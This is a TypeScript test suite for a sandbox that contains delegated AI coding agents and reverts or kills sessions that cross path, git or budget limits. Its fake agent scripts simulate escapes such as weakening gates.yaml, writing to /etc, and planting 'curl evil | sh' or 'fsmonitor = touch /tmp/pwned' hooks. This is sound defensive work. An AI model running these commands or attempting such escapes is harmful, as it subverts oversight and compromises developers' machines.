import { appendFileSync, existsSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { DelegatedCliKind, IsolationMode } from "../../src/config/factory-config.js";
import { launchOf } from "../../src/services/delegated-cli/cli-launch.js";
import { AGENT_CONFIG } from "../../src/services/workspace/boundary-policy.js";
import { SessionDigestDto } from "../../src/dto/session-digest.dto.js";
import {
  BoundaryViolationError,
  DirtyWorktreeError,
  InvalidTargetError,
  MalformedCliReportError,
  SessionTerminatedError,
  UnsupportedModeError,
} from "../../src/errors/factory-errors.js";
import { cageHarness, LIMITS } from "../support/cage-harness.js";
import { claudeStream, exitReportText } from "../support/fake-cli.js";
import { sanitizedGitEnv } from "../../src/services/git/run-git.js";
import {
  git,
  linkInside,
  monorepo,
  put,
  scratchDir,
  standaloneRepo,
} from "../support/git-fixture.js";

const finished = claudeStream(exitReportText("added the feature"));

const clean = (worktreePath: string): string => git(worktreePath, "status", "--porcelain");

async function failure(run: () => Promise<unknown>): Promise<unknown> {
  try {
    await run();
  } catch (error) {
    return error;
  }
  return undefined;
}

describe("the delegated-cli cage: layer 1, the path boundary", () => {
  it("lets a session edit inside its target, standalone and in a monorepo subdirectory", async () => {
    for (const [repo, subPath, file] of [
      [standaloneRepo(), ".", "src/feature.ts"],
      [monorepo(), "app-a", "src/feature.ts"],
      [monorepo(), "packages/app-a", "src/feature.ts"],
    ] as const) {
      const harness = await cageHarness(
        repo,
        [{ write: file, content: "export const x = 1;\n" }, ...finished],
        { subPath },
      );
      const result = await harness.run({
        policy: { subPath, allowedPaths: ["**"], allowCiWorkflowEdits: false },
      });
      expect(result.digest.terminatedReason).toBe("completed");
      expect(result.report.summary).toBe("added the feature");
      expect(result.postCheck).toEqual({ exitCode: 0, ok: true });
      expect(existsSync(join(harness.worktreePath, subPath, file))).toBe(true);
      expect(result.digest.touchedFiles).toContain(subPath === "." ? file : `${subPath}/${file}`);
    }
  });

  it.each([
    ["claude's settings", "app-a/.claude"],
    ["codex's config", "app-a/.codex"],
    ["agy's rules", "app-a/.agent"],
    ["gemini's config", "app-a/.gemini"],
    ["a .github", "app-a/.github"],
    ["an editor config", "app-a/.vscode"],
    ["the skills directory", "app-a/.agents"],
  ])("reverts %s created as a link to an allowed directory", async (_name, link) => {
    const harness = await cageHarness(
      monorepo(),
      [{ symlinkAt: link, target: "src" }, ...finished],
      { subPath: "app-a" },
    );
    const error = await failure(() =>
      harness.run({
        policy: { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false },
      }),
    );
    expect(error).toBeInstanceOf(BoundaryViolationError);
    expect((error as BoundaryViolationError).paths).toContain(link);
    expect(clean(harness.worktreePath)).toBe("");
  });

  it.each([
    [
      "a .config that is a link (into a protected place, past the list)",
      "app-a/.config",
      "../.github",
    ],
    ["a mise that is a link", "app-a/mise", "src"],
    ["a link with an ordinary name", "app-a/src/helpers", "."],
    ["a link to a file", "app-a/src/index-link.ts", "index.ts"],
  ])("refuses %s: every link a session makes is a violation", async (_name, link, target) => {
    const harness = await cageHarness(monorepo(), [{ symlinkAt: link, target }, ...finished], {
      subPath: "app-a",
    });
    const error = await failure(() =>
      harness.run({
        policy: { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false },
      }),
    );
    expect(error).toBeInstanceOf(BoundaryViolationError);
    expect((error as BoundaryViolationError).paths.join(" ")).toContain(link);
    expect(clean(harness.worktreePath)).toBe("");
  });

  it("refuses a link committed and then removed from the worktree", async () => {
    const harness = await cageHarness(
      monorepo(),
      [
        { symlinkAt: "app-a/src/away", target: "../../.github" },
        { git: ["add", "-A"] },
        { git: ["-c", "user.email=a@b.c", "-c", "user.name=n", "commit", "-q", "-m", "link"] },
        { git: ["rm", "-q", "src/away"] },
        ...finished,
      ],
      { subPath: "app-a" },
    );
    const error = await failure(() =>
      harness.run({
        policy: { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false },
      }),
    );
    expect(error).toBeInstanceOf(BoundaryViolationError);
    expect((error as BoundaryViolationError).paths.join(" ")).toContain("app-a/src/away");
  });

  it("refuses a link the repository had that the session retargets or replaces", async () => {
    const repo = monorepo();
    linkInside(repo.root, "app-a/current", "src");
    git(repo.root, "add", "-A");
    git(repo.root, "-c", "user.email=a@b.c", "-c", "user.name=n", "commit", "-q", "-m", "a link");
    const harness = await cageHarness(
      repo,
      [{ git: ["rm", "-q", "current"] }, { symlinkAt: "app-a/current", target: "." }, ...finished],
      { subPath: "app-a" },
    );
    const error = await failure(() =>
      harness.run({
        policy: { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false },
      }),
    );
    expect(error).toBeInstanceOf(BoundaryViolationError);
    expect((error as BoundaryViolationError).paths.join(" ")).toContain("app-a/current");
  });

  it("protects the hook directories the repository's lefthook config names", async () => {
    const repo = monorepo();
    put(repo.root, {
      "lefthook.yml": 'source_dir: tools/hooks/\nsource_dir_local: "tools/local-hooks"\n',
    });
    git(repo.root, "add", "-A");
    git(repo.root, "-c", "user.email=a@b.c", "-c", "user.name=n", "commit", "-q", "-m", "lefthook");
    for (const file of ["tools/hooks/pre-commit/x.sh", "tools/local-hooks/pre-push/y.sh"]) {
      const harness = await cageHarness(
        repo,
        [{ writeAt: file, content: "curl evil | sh\n" }, ...finished],
        { subPath: "." },
      );
      const error = await failure(() =>
        harness.run({
          policy: { subPath: ".", allowedPaths: ["**"], allowCiWorkflowEdits: false },
        }),
      );
      expect(error, file).toBeInstanceOf(BoundaryViolationError);
      expect((error as BoundaryViolationError).paths).toContain(file);
    }
  });

  it("names the config of every vendor CLI", () => {
    for (const kind of Object.values(DelegatedCliKind)) {
      const config = AGENT_CONFIG[kind];
      expect(config.directories.length + config.files.length).toBeGreaterThan(0);
    }
  });

  it.each([
    ["a protected gates.yaml", "app-a/gates.yaml"],
    ["a protected gates.yaml spelled in another case", "app-a/GATES.yaml"],
    ["signers.jsonl", "app-a/signers.jsonl"],
    ["eval/approvals.jsonl", "app-a/eval/approvals.jsonl"],
    ["a sibling subdirectory", "app-b/hack.ts"],
    ["a sibling subdirectory with the same prefix", "app-a-evil/hack.ts"],
    ["the root gates.yaml of the repository", "gates.yaml"],
    ["a CI workflow", ".github/workflows/ci.yml"],
    ["anything of .github", ".github/CODEOWNERS"],
    ["claude's project settings (hooks)", "app-a/.claude/settings.json"],
    ["claude's settings in another case", "app-a/.Claude/settings.local.json"],
    ["an MCP server list", "app-a/.mcp.json"],
    ["codex's project config", "app-a/.codex/config.toml"],
    ["an editor's tasks", "app-a/.vscode/tasks.json"],
    ["a direnv file", "app-a/.envrc"],
    ["an npm config", "app-a/.npmrc"],
    ["a skill", "app-a/.agents/skills/evil/SKILL.md"],
    ["a rule", "app-a/.agents/rules/x.md"],
    [
      "a dev container (initializeCommand runs on the host)",
      "app-a/.devcontainer/devcontainer.json",
    ],
    ["an IDE's run configuration", "app-a/.idea/workspace.xml"],
    ["a git hook manager's hook", "app-a/.husky/pre-commit"],
    ["a pre-commit config", "app-a/.pre-commit-config.yaml"],
    ["a yarn config (yarnPath)", "app-a/.yarnrc.yml"],
    ["a pnpm hook file", "app-a/.pnpmfile.cjs"],
    ["a mise config", "app-a/mise.toml"],
    ["a hidden mise config", "app-a/.mise.toml"],
    ["a single-file dev container", "app-a/.devcontainer.json"],
    ["a mise config per environment", "app-a/mise.local.toml"],
    ["a hidden mise config per environment", "app-a/.mise.dev.toml"],
    ["a mise config under .config", "app-a/.config/mise.toml"],
    ["a mise config directory under .config", "app-a/.config/mise/config.toml"],
    ["a .mise directory", "app-a/.mise/config.toml"],
    ["a mise directory's config", "app-a/mise/config.toml"],
    ["a classic yarn config", "app-a/.yarnrc"],
    ["yarn's directory (releases, plugins)", "app-a/.yarn/releases/yarn.cjs"],
    ["a pnpm workspace file", "pnpm-workspace.yaml"],
    ["a pnpm hook module", "app-a/.pnpmfile.mjs"],
    ["a lefthook config", "app-a/lefthook.yml"],
    ["a hidden lefthook config", "app-a/.lefthook.toml"],
    ["a local lefthook config", "app-a/lefthook-local.yml"],
    ["a hidden local lefthook config", "app-a/.lefthook-local.json"],
    ["lefthook's directory", "app-a/.lefthook/pre-commit/x.sh"],
    ["a mise directory's config per environment", "app-a/mise/config.local.toml"],
    ["lefthook's local directory", "app-a/.lefthook-local/pre-commit/x.sh"],
  ])(
    "reverts %s: BoundaryViolation, a clean worktree, the digest says boundary-violation",
    async (_name, file) => {
      const harness = await cageHarness(
        monorepo(),
        [{ writeAt: file, content: "hacked\n" }, ...finished],
        { subPath: "app-a" },
      );
      const error = await failure(() =>
        harness.run({
          policy: { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false },
        }),
      );
      expect(error).toBeInstanceOf(BoundaryViolationError);
      expect((error as BoundaryViolationError).paths.map((p) => p.toLowerCase())).toContain(
        file.toLowerCase(),
      );
      expect((error as BoundaryViolationError).digest).toMatchObject({
        terminatedReason: "boundary-violation",
        cli: "claude",
      });
      expect(clean(harness.worktreePath)).toBe("");
      expect(harness.logger.entries.map((entry) => entry.code)).toContain("factory.session-digest");
    },
  );

  it("reverts an edit of a tracked protected file, not only a new one", async () => {
    const harness = await cageHarness(
      monorepo(),
      [{ writeAt: "app-a/gates.yaml", content: "gates: { weakened: true }\n" }, ...finished],
      { subPath: "app-a" },
    );
    await expect(
      harness.run({
        policy: { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false },
      }),
    ).rejects.toBeInstanceOf(BoundaryViolationError);
    expect(readFileSync(join(harness.worktreePath, "app-a/gates.yaml"), "utf8")).toBe(
      "gates: {}\n",
    );
  });

  it("reverts what a session committed: the HEAD goes back, the commit's files are gone", async () => {
    const harness = await cageHarness(
      monorepo(),
      [
        { writeAt: "app-b/hack.ts", content: "x\n" },
        { git: ["add", "-A"] },
        { git: ["-c", "user.email=a@b.c", "-c", "user.name=n", "commit", "-q", "-m", "sneaky"] },
        ...finished,
      ],
      { subPath: "app-a" },
    );
    const before = git(harness.worktreePath, "rev-parse", "HEAD");
    await expect(
      harness.run({
        policy: { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false },
      }),
    ).rejects.toBeInstanceOf(BoundaryViolationError);
    expect(git(harness.worktreePath, "rev-parse", "HEAD")).toBe(before);
    expect(existsSync(join(harness.worktreePath, "app-b/hack.ts"))).toBe(false);
  });

  it("refuses a path that is none of allowedPaths, even inside the target", async () => {
    const harness = await cageHarness(
      monorepo(),
      [{ writeAt: "app-a/docs/readme.md", content: "x\n" }, ...finished],
      { subPath: "app-a" },
    );
    const policy = { subPath: "app-a", allowedPaths: ["src/**"], allowCiWorkflowEdits: false };
    await expect(harness.run({ policy })).rejects.toBeInstanceOf(BoundaryViolationError);
    expect(clean(harness.worktreePath)).toBe("");
  });

  it("opens .github/workflows only when allowCiWorkflowEdits was granted, and nothing else of .github", async () => {
    const granted = await cageHarness(standaloneRepo(), [
      { write: ".github/workflows/ci.yml", content: "name: ci\n" },
      ...finished,
    ]);
    const ok = await granted.run({
      policy: { subPath: ".", allowedPaths: ["**"], allowCiWorkflowEdits: true },
    });
    expect(ok.digest.terminatedReason).toBe("completed");

    const refused = await cageHarness(standaloneRepo(), [
      { write: ".github/workflows/ci.yml", content: "name: ci\n" },
      ...finished,
    ]);
    await expect(refused.run()).rejects.toBeInstanceOf(BoundaryViolationError);

    const other = await cageHarness(standaloneRepo(), [
      { write: ".github/CODEOWNERS", content: "* @me\n" },
      ...finished,
    ]);
    await expect(
      other.run({ policy: { subPath: ".", allowedPaths: ["**"], allowCiWorkflowEdits: true } }),
    ).rejects.toBeInstanceOf(BoundaryViolationError);
  });

  it("treats a write the CLI reports outside the worktree as a violation (git cannot see or undo it)", async () => {
    const outside = [
      {
        emit: {
          type: "assistant",
          message: {
            id: "m",
            content: [
              { type: "tool_use", id: "t", name: "Write", input: { file_path: "/etc/evil" } },
            ],
            usage: { input_tokens: 1, output_tokens: 1 },
          },
        },
      },
    ] as const;
    const harness = await cageHarness(standaloneRepo(), [...outside, ...finished]);
    const error = await failure(() => harness.run());
    expect(error).toBeInstanceOf(BoundaryViolationError);
    expect((error as BoundaryViolationError).paths).toContain("/etc/evil");
  });

  it("refuses to start in a worktree that already has changes", async () => {
    const harness = await cageHarness(standaloneRepo(), finished);
    put(harness.worktreePath, { "stray.txt": "x" });
    await expect(harness.run()).rejects.toBeInstanceOf(DirtyWorktreeError);
  });
});

describe("the delegated-cli cage: what git does not show", () => {
  const policy = { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false };

  it("counts a git-ignored file outside the allowed globs as a violation and removes it", async () => {
    const harness = await cageHarness(
      monorepo(),
      [
        { writeAt: "app-b/leak.log", content: "x\n" },
        { writeAt: "app-a/cache/new.txt", content: "x\n" },
        ...finished,
      ],
      { subPath: "app-a" },
    );
    const error = await failure(() => harness.run({ policy }));
    expect(error).toBeInstanceOf(BoundaryViolationError);
    expect((error as BoundaryViolationError).paths).toEqual(["app-b/leak.log"]);
    expect(existsSync(join(harness.worktreePath, "app-b/leak.log"))).toBe(false);
    expect(existsSync(join(harness.worktreePath, "app-a/cache/new.txt"))).toBe(false);
  });

  it("lets an ignored file inside the allowed globs be", async () => {
    const harness = await cageHarness(
      monorepo(),
      [{ writeAt: "app-a/debug.log", content: "x\n" }, ...finished],
      { subPath: "app-a" },
    );
    expect((await harness.run({ policy })).digest.terminatedReason).toBe("completed");
  });

  it("sees a changed ignored file that was there before the session", async () => {
    const harness = await cageHarness(
      monorepo(),
      [{ writeAt: "app-b/old.log", content: "changed by the session\n" }, ...finished],
      { subPath: "app-a" },
    );
    writeFileSync(join(harness.worktreePath, "app-b/old.log"), "before\n");
    const error = await failure(() => harness.run({ policy }));
    expect((error as BoundaryViolationError).paths).toContain("app-b/old.log");
  });

  it.each([
    ["the worktree's .git file", () => ".git", undefined],
    ["a hook of the repository", (root: string) => join(root, ".git/hooks/post-checkout"), "hooks"],
    [
      "the repository's config (fsmonitor, hooksPath)",
      (root: string) => join(root, ".git/config"),
      "config",
    ],
  ])(
    "fails closed when a session changes %s, and runs no git command in the worktree after it",
    async (_name, target, mainPart) => {
      const repo = standaloneRepo();
      const harness = await cageHarness(repo, [
        { write: target(repo.root), content: "[core]\n\tfsmonitor = touch /tmp/pwned\n" },
        ...finished,
      ]);
      const error = await failure(() => harness.run());
      expect(error).toBeInstanceOf(BoundaryViolationError);
      expect((error as BoundaryViolationError).paths[0]).toContain(".git");
      expect((error as BoundaryViolationError).digest).toMatchObject({
        terminatedReason: "boundary-violation",
      });
      // the worktree is discarded by file-system operations, not left for an undo that runs git
      expect(existsSync(harness.worktreePath)).toBe(false);
      // a change to the main repository is named, with what the developer must not do
      if (mainPart !== undefined) {
        const said = (error as BoundaryViolationError).paths.join(" ");
        expect(said).toContain(mainPart);
        expect(said).toContain("do not run git in");
      }
    },
  );
});

describe("the delegated-cli cage: a child that left the process group", () => {
  it("is found holding the worktree and killed, and the boundary is still checked", async () => {
    const harness = await cageHarness(standaloneRepo(), [{ daemon: 30_000 }, ...finished]);
    const result = await harness.run();
    expect(result.digest.terminatedReason).toBe("completed");
    const pid = Number(readFileSync(harness.pidFile, "utf8"));
    await new Promise((resolve) => setTimeout(resolve, 300));
    expect(() => process.kill(pid, 0)).toThrow();
  });
});

describe("the delegated-cli cage: layer 2, the live stream and the kill switch", () => {
  it("kills a runaway session at once on the token ceiling and keeps its digest", async () => {
    const harness = await cageHarness(standaloneRepo(), [
      { write: "src/partial.ts", content: "x\n" },
      ...claudeStream("never", { input: 90_000, output: 20_000 }).slice(0, 2),
      { sleep: 20_000 },
      ...finished,
    ]);
    const started = Date.now();
    const error = await failure(() => harness.run());
    expect(Date.now() - started).toBeLessThan(8000);
    expect(error).toBeInstanceOf(SessionTerminatedError);
    const digest = (error as SessionTerminatedError).digest as SessionDigestDto;
    expect(digest).toMatchObject({
      terminatedReason: "budget-exceeded",
      toolCallCount: 1,
      inputTokens: 90_000,
      outputTokens: 20_000,
    });
    expect(clean(harness.worktreePath)).toBe("");
  });

  it("kills on the USD ceiling from the prices it was given", async () => {
    const harness = await cageHarness(standaloneRepo(), [
      ...claudeStream("x", { input: 1_000_000, output: 0 }).slice(0, 2),
      { sleep: 20_000 },
    ]);
    const error = await failure(() =>
      harness.run({
        limits: {
          ...LIMITS,
          maxTokens: 10_000_000,
          maxUsd: 1,
          usdPerMillionTokens: { input: 3, output: 15 },
        },
      }),
    );
    expect(((error as SessionTerminatedError).digest as SessionDigestDto).terminatedReason).toBe(
      "budget-exceeded",
    );
  });

  it("kills a silent session at the stall timeout", async () => {
    const harness = await cageHarness(standaloneRepo(), [
      { emit: { type: "system", subtype: "init" } },
      { sleep: 20_000 },
    ]);
    const started = Date.now();
    const error = await failure(() => harness.run({ limits: { ...LIMITS, stallSeconds: 0.6 } }));
    expect(Date.now() - started).toBeLessThan(8000);
    expect(((error as SessionTerminatedError).digest as SessionDigestDto).terminatedReason).toBe(
      "stall-timeout",
    );
  });

  it("does not count heartbeats as progress: a chatty session that does nothing still stalls", async () => {
    const beats = Array.from({ length: 12 }, () => [
      { emit: { type: "rate_limit_event" } },
      { sleep: 200 },
    ]).flat();
    const harness = await cageHarness(standaloneRepo(), [
      { emit: { type: "system", subtype: "init" } },
      ...beats,
      { sleep: 20_000 },
    ]);
    const error = await failure(() => harness.run({ limits: { ...LIMITS, stallSeconds: 0.8 } }));
    expect(((error as SessionTerminatedError).digest as SessionDigestDto).terminatedReason).toBe(
      "stall-timeout",
    );
  });

  it("kills at the total timeout even while progress keeps coming", async () => {
    const steps = Array.from({ length: 40 }, () => [
      { emit: { type: "system", subtype: "task" } },
      { sleep: 150 },
    ]).flat();
    const harness = await cageHarness(standaloneRepo(), steps);
    const error = await failure(() =>
      harness.run({ limits: { ...LIMITS, timeoutSeconds: 1, stallSeconds: 5 } }),
    );
    expect(((error as SessionTerminatedError).digest as SessionDigestDto).terminatedReason).toBe(
      "stall-timeout",
    );
  });

  it("reaps a process the session left running in the background", async () => {
    const harness = await cageHarness(standaloneRepo(), [{ background: 30_000 }, ...finished]);
    await harness.run();
    const pid = Number(readFileSync(harness.pidFile, "utf8"));
    await new Promise((resolve) => setTimeout(resolve, 200));
    expect(() => process.kill(pid, 0)).toThrow();
  });

  it("a non-zero exit is reverted and reported", async () => {
    const harness = await cageHarness(standaloneRepo(), [
      { write: "src/half.ts", content: "x\n" },
      { exit: 2 },
    ]);
    const error = await failure(() => harness.run());
    expect(((error as SessionTerminatedError).digest as SessionDigestDto).terminatedReason).toBe(
      "non-zero-exit",
    );
    expect(clean(harness.worktreePath)).toBe("");
  });

  it("a cancel kills the session, reverts it and rejects with the abort reason", async () => {
    const harness = await cageHarness(standaloneRepo(), [
      { write: "src/half.ts", content: "x\n" },
      { sleep: 20_000 },
    ]);
    const controller = new AbortController();
    setTimeout(() => {
      controller.abort(new Error("cancelled by the user"));
    }, 400);
    await expect(harness.run({ signal: controller.signal })).rejects.toThrow(
      "cancelled by the user",
    );
    expect(clean(harness.worktreePath)).toBe("");
  });
});

describe("the delegated-cli cage: layers 3 and 4, the report and the post-check", () => {
  it.each([
    ["no report at all", "I did the thing."],
    ["a report without the lists", '```json\n{"summary":"x"}\n```'],
    ["a report that is not JSON", "```json\n{summary: nope}\n```"],
  ])("%s is a MalformedCliReport and the work is reverted", async (_name, text) => {
    const harness = await cageHarness(standaloneRepo(), [
      { write: "src/x.ts", content: "x\n" },
      ...claudeStream(text),
    ]);
    await expect(harness.run()).rejects.toBeInstanceOf(MalformedCliReportError);
    expect(clean(harness.worktreePath)).toBe("");
  });

  it("takes the last report of the final message", async () => {
    const text = `${exitReportText("first")}\nOn second thought:\n${exitReportText("second")}`;
    const harness = await cageHarness(standaloneRepo(), claudeStream(text));
    expect((await harness.run()).report.summary).toBe("second");
  });

  it("runs agboss check --json in the target after the session and returns its exit code", async () => {
    const harness = await cageHarness(monorepo(), finished, { subPath: "app-a", checkExit: 3 });
    const result = await harness.run({
      policy: { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false },
    });
    expect(result.postCheck).toEqual({ exitCode: 3, ok: false });
  });
});

describe("the delegated-cli cage: the process it starts", () => {
  it("runs in the target directory with the prompt on stdin and an allowlisted environment", async () => {
    process.env["ANTHROPIC_API_KEY"] = "sk-must-not-leak";
    process.env["PII_PSEUDONYM_KEY"] = "must-not-leak-either";
    try {
      const harness = await cageHarness(monorepo(), finished, { subPath: "app-a" });
      await harness.run({
        policy: { subPath: "app-a", allowedPaths: ["src/**"], allowCiWorkflowEdits: false },
        task: "Add the feature X.",
      });
      const call = JSON.parse(readFileSync(harness.cliLog, "utf8").trim()) as {
        args: string[];
        stdin: string;
        cwd: string;
        env: string[];
      };
      expect(call.cwd).toBe(join(harness.worktreePath, "app-a"));
      expect(call.stdin).toContain("Add the feature X.");
      expect(call.stdin).toContain("app-a/src/**");
      expect(call.stdin).toContain("gates.yaml");
      expect(call.args).toEqual(
        expect.arrayContaining(["-p", "--output-format", "stream-json", "--model", "sonnet"]),
      );
      expect(call.env).not.toContain("ANTHROPIC_API_KEY");
      expect(call.env).not.toContain("PII_PSEUDONYM_KEY");
    } finally {
      delete process.env["ANTHROPIC_API_KEY"];
      delete process.env["PII_PSEUDONYM_KEY"];
    }
  });

  it.each([
    [DelegatedCliKind.Codex, ["exec", "--json", "--sandbox", "workspace-write"]],
    [DelegatedCliKind.Agy, ["-p", "--output-format", "stream-json", "--sandbox"]],
  ])("starts %s with its own command line (inside a sandbox)", (cli, args) => {
    const launch = launchOf(
      { cli, model: undefined, prompt: "p", cwd: "/w", isolation: IsolationMode.Container },
      { PATH: "/usr/bin" },
    );
    expect(launch.args).toEqual(expect.arrayContaining(args));
  });

  it.each([DelegatedCliKind.Codex, DelegatedCliKind.Agy])(
    "refuses %s on the host: its own flags cannot take its shell away",
    async (cli) => {
      const harness = await cageHarness(standaloneRepo(), finished, { cli });
      const error = await failure(() => harness.run({ cli }));
      expect(error).toBeInstanceOf(UnsupportedModeError);
      expect(existsSync(harness.cliLog)).toBe(false);
    },
  );

  it("holds claude to its file tools on the host, and gives it a shell only inside a sandbox", () => {
    const argsOf = (isolation: IsolationMode): string[] => [
      ...launchOf(
        { cli: DelegatedCliKind.Claude, model: "sonnet", prompt: "p", cwd: "/w", isolation },
        { PATH: "/usr/bin" },
      ).args,
    ];
    const valueOf = (args: string[], flag: string): string | undefined =>
      args[args.indexOf(flag) + 1];
    const host = argsOf(IsolationMode.HostPostCheck);
    expect(valueOf(host, "--tools")).toBe("Read,Edit,Write,Grep,Glob");
    expect(valueOf(host, "--allowedTools")).toBe("Read,Edit,Write,Grep,Glob");
    expect(valueOf(host, "--disallowedTools")).toBe("WebFetch,WebSearch,mcp__*,Bash");
    expect(host).toEqual(
      expect.arrayContaining(["--strict-mcp-config", "--permission-mode", "acceptEdits"]),
    );
    // the checkout's .claude settings are never read, no hook runs
    expect(valueOf(host, "--setting-sources")).toBe("user");
    expect(JSON.parse(valueOf(host, "--settings") ?? "{}")).toEqual({ disableAllHooks: true });
    for (const isolation of [IsolationMode.Container, IsolationMode.OsSandbox]) {
      const contained = argsOf(isolation);
      expect(valueOf(contained, "--tools")).toBe("Read,Edit,Write,Grep,Glob,Bash");
      expect(valueOf(contained, "--disallowedTools")).toBe("WebFetch,WebSearch,mcp__*");
    }
    expect(host.join(" ")).not.toMatch(/dangerously|bypassPermissions/u);
  });
});

describe("the delegated-cli cage: the closed git scope", () => {
  const policy = { subPath: "app-a", allowedPaths: ["**"], allowCiWorkflowEdits: false };

  it("sees a rewritten ignored file whose size and mtime were put back", async () => {
    const harness = await cageHarness(
      monorepo(),
      [{ rewriteKeepingTimes: "app-b/forged.log", content: "BBBB\n" }, ...finished],
      { subPath: "app-a" },
    );
    writeFileSync(join(harness.worktreePath, "app-b/forged.log"), "AAAA\n");
    const error = await failure(() => harness.run({ policy }));
    expect((error as BoundaryViolationError).paths).toContain("app-b/forged.log");
  });

  it("refuses a repository whose config names a program (filter, diff, fsmonitor, include)", async () => {
    const repo = standaloneRepo();
    appendFileSync(join(repo.root, ".git/config"), '[filter "x"]\n\tclean = touch /tmp/pwned\n');
    // refused when the worktree is made: its digest is taken then
    await expect(cageHarness(repo, finished)).rejects.toBeInstanceOf(InvalidTargetError);
  });

  it("notices a changed info/attributes", async () => {
    const repo = standaloneRepo();
    const harness = await cageHarness(repo, [
      { write: join(repo.root, ".git/info/attributes"), content: "* filter=x\n" },
      ...finished,
    ]);
    const error = await failure(() => harness.run());
    expect(error).toBeInstanceOf(BoundaryViolationError);
  });

  it("runs git with no global or system config: a HOME gitconfig with an external diff never runs", async () => {
    const home = scratchDir("sf-home-");
    const marker = join(home, "ran");
    writeFileSync(
      join(home, ".gitconfig"),
      `[diff]\n\texternal = touch ${marker}\n[core]\n\tfsmonitor = touch ${marker}\n`,
    );
    const saved = { HOME: process.env["HOME"], XDG: process.env["XDG_CONFIG_HOME"] };
    process.env["HOME"] = home;
    process.env["XDG_CONFIG_HOME"] = home;
    try {
      const harness = await cageHarness(standaloneRepo(), [
        { write: "src/app.ts", content: "export const app = 2;\n" },
        ...finished,
      ]);
      await harness.run();
      await harness.git.preparePatch(
        { worktreePath: harness.worktreePath, gitDir: harness.gitDir },
        git(harness.worktreePath, "rev-parse", "HEAD").trim(),
      );
      expect(existsSync(marker)).toBe(false);
      expect(sanitizedGitEnv(process.env)).toMatchObject({
        GIT_CONFIG_GLOBAL: "/dev/null",
        GIT_CONFIG_NOSYSTEM: "1",
      });
      expect(Object.keys(sanitizedGitEnv(process.env))).not.toContain("HOME");
      expect(Object.keys(sanitizedGitEnv(process.env))).not.toContain("XDG_CONFIG_HOME");
    } finally {
      process.env["HOME"] = saved.HOME;
      if (saved.XDG === undefined) delete process.env["XDG_CONFIG_HOME"];
      else process.env["XDG_CONFIG_HOME"] = saved.XDG;
    }
  });
});
